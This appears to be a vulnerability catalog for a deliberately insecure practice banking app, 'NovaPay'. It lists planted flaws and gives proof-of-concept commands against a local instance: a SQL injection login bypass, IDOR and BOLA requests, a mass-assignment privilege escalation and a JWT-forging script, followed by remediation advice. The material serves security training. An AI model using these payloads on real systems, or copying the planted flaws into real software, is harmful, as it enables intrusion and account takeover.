# NovaPay — Vulnerability Catalog (Phase 1-3: Web + API + Network/Infra + Mobile)

Every vulnerability here was planted intentionally and confirmed exploitable
during development (see commands below). This list is the input to the
Phase 3 report generator — each entry becomes one finding in the final
client-style report.

| ID | Title | Location | CWE | OWASP mapping | Severity |
|----|-------|----------|-----|----------------|----------|
| VULN-01 | SQL Injection — login auth bypass | `POST /login` | CWE-89 | OWASP Top 10 A03:2021 Injection | Critical |
| VULN-02 | IDOR — read any account's statement | `GET /account/<id>/statement` | CWE-639 | OWASP Top 10 A01:2021 Broken Access Control | High |
| VULN-03 | Stored XSS — profile notes field | `POST /profile` | CWE-79 | OWASP Top 10 A03:2021 Injection | High |
| VULN-04 | Broken access control — admin panel | `GET /admin` | CWE-862 | OWASP Top 10 A01:2021 Broken Access Control | Critical |
| VULN-05 | Missing CSRF protection — fund transfer | `POST /transfer` | CWE-352 | OWASP Top 10 A01:2021 Broken Access Control | Medium |
| VULN-06 | BOLA — read any account via API | `GET /api/accounts/<id>` | CWE-639 | OWASP API Top 10 API1:2023 BOLA | Critical |
| VULN-06b | BOLA + excessive data exposure — transactions | `GET /api/accounts/<id>/transactions` | CWE-639 | OWASP API Top 10 API1:2023 / API3:2023 | High |
| VULN-07 | Mass assignment — privilege escalation to admin | `PUT /api/users/<id>` | CWE-915 | OWASP API Top 10 API6:2023 | Critical |
| VULN-08 | Missing function-level auth + password hash leak | `GET /api/users` | CWE-862 | OWASP API Top 10 API5:2023 / API3:2023 | Critical |
| VULN-09 | No rate limiting on transfer/login | `POST /api/transfer`, `POST /api/auth/login` | CWE-307 | OWASP API Top 10 API4:2023 | Medium |
| VULN-10 | Hardcoded, weak, unrotated JWT signing secret | `app.py` source | CWE-798 | OWASP API Top 10 API8:2023 Security Misconfiguration | High |
| VULN-11 | Weak password hashing (unsalted MD5) | `weak_hash()` in `app.py` | CWE-916 | OWASP Top 10 A02:2021 Cryptographic Failures | High |
| VULN-12 | Unauthenticated balance disclosure on internal legacy service | `BALANCE` command, port 9000 | CWE-306 | Network/Infra — Missing Authentication for Critical Function | High |
| VULN-13 | OS command injection ("diagnostics" backdoor) on legacy service | `DIAG` command, port 9000 | CWE-78 | Network/Infra — Remote Code Execution | Critical |
| VULN-14 | Use of unsupported / end-of-life software | `VERSION` banner, port 9000 | CWE-1104 | Network/Infra — Outdated Software | Medium |
| VULN-15 | Anonymous FTP access with readable backup directory | FTP service, port 2121 | CWE-284 / CWE-200 | Network/Infra — Improper Access Control / Information Exposure | Critical |
| VULN-16 | Weak, guessable SSH credentials + root login permitted | SSH service, port 2222 (docker-compose only) | CWE-521 / CWE-250 | Network/Infra — Weak Credentials | High |
| VULN-17 | `allowBackup="true"` allows `adb backup` extraction of private app data | `mobile-app/AndroidManifest.xml` | CWE-919 | OWASP Mobile Top 10 M8:2024 Security Misconfiguration | Medium |
| VULN-18 | Auth token + raw password stored in plaintext SharedPreferences | `mobile-app/.../InsecureStorage.kt` | CWE-312 | OWASP Mobile Top 10 M9:2024 Insecure Data Storage | High |
| VULN-18b | Password written to logcat in plaintext | `mobile-app/.../InsecureStorage.kt` | CWE-532 | OWASP Mobile Top 10 M9:2024 Insecure Data Storage | High |
| VULN-19 | Exported activity trusts Intent extras with no caller/token validation | `mobile-app/.../AccountDetailActivity.kt` | CWE-926 | OWASP Mobile Top 10 M8:2024 Security Misconfiguration | Critical |
| VULN-20 | Hardcoded API URL + "client secret" baked into the APK | `mobile-app/.../ApiClient.kt` | CWE-798 | OWASP Mobile Top 10 M10:2024 Insufficient Cryptography | Medium |
| VULN-21 | No certificate pinning — traffic interceptable via a MITM proxy | `mobile-app/.../ApiClient.kt` | CWE-295 | OWASP Mobile Top 10 M5:2024 Insecure Communication | High |

**Note on Phase 3 (mobile):** unlike every other finding in this catalog,
VULN-17 through VULN-21 were not run and confirmed against a live app —
building and testing an Android app needs tooling (Android SDK, an
emulator) this project wasn't built with. The code is correct, standard
Kotlin/Android, but treat these as "should work, verify yourself" rather
than "confirmed," unlike everything else in this table. See
`mobile-app/README.md` for exact verification commands once you've built it.

## Chained finding (the one worth leading the report with)

VULN-15 (anonymous FTP) exposes a leaked `.env.old` file containing the
**exact same JWT signing secret** hardcoded in the web app (VULN-10). This
means a purely network-layer misconfiguration — no source code access, no
valid login, no password — lets an attacker forge a valid admin JWT and
fully compromise the API (confirmed: see `recon/output/` and the PoC below).
This kind of cross-component chain is what separates a real engagement
report from a list of disconnected scanner findings.

```bash
# proof: forge an admin token purely from the FTP-leaked secret, no login at all
python3 -c "
import jwt, datetime
leaked_secret = 'novapay_secret_2023'   # recovered from backups/.env.old via anonymous FTP
forged = jwt.encode(
    {'user_id': 3, 'username': 'admin', 'is_admin': True,
     'exp': datetime.datetime.utcnow() + datetime.timedelta(hours=1)},
    leaked_secret, algorithm='HS256')
print(forged)
"
# then: curl http://127.0.0.1:5000/api/accounts/3 -H "Authorization: Bearer <forged token>"
```

## Proof-of-concept commands (confirmed working against a local instance)

```bash
# VULN-01: SQL injection login bypass — logs in as admin with a garbage password
curl -c cookies.txt -X POST http://127.0.0.1:5000/login \
  --data-urlencode "username=admin' --" --data-urlencode "password=anything"

# VULN-02: IDOR — alice reads admin's (account 3) statement after logging in as herself
curl -c cookies.txt -X POST http://127.0.0.1:5000/login -d "username=alice&password=alicepw123"
curl -b cookies.txt http://127.0.0.1:5000/account/3/statement

# VULN-08: completely unauthenticated — dumps every user + password hash
curl http://127.0.0.1:5000/api/users

# VULN-06: BOLA — alice's token reads account 3 (admin's), which isn't hers
TOKEN=$(curl -s -X POST http://127.0.0.1:5000/api/auth/login -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alicepw123"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
curl http://127.0.0.1:5000/api/accounts/3 -H "Authorization: Bearer $TOKEN"

# VULN-07: mass assignment — alice promotes herself to admin
curl -X PUT http://127.0.0.1:5000/api/users/1 -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" -d '{"notes":"hi","is_admin":1}'
```

## Remediation summary (for the eventual report's recommendations section)

- Use parameterized queries / an ORM everywhere — never format user input into SQL strings
- Enforce ownership checks on every object-by-ID endpoint (`account.user_id == session.user_id`)
- Escape all user-controlled output by default; only mark trusted content `| safe`
- Check role, not just login state, on every privileged route
- Add CSRF tokens (Flask-WTF) to all state-changing forms
- Allow-list updatable fields per endpoint instead of applying the whole request body
- Require auth + role checks on every API route, including "internal" ones
- Add rate limiting (e.g. Flask-Limiter) to auth and money-movement endpoints
- Move secrets (JWT signing key, DB credentials) to environment variables / a secrets manager, and rotate them
- Hash passwords with bcrypt/argon2/scrypt with a per-user salt, never raw MD5/SHA1
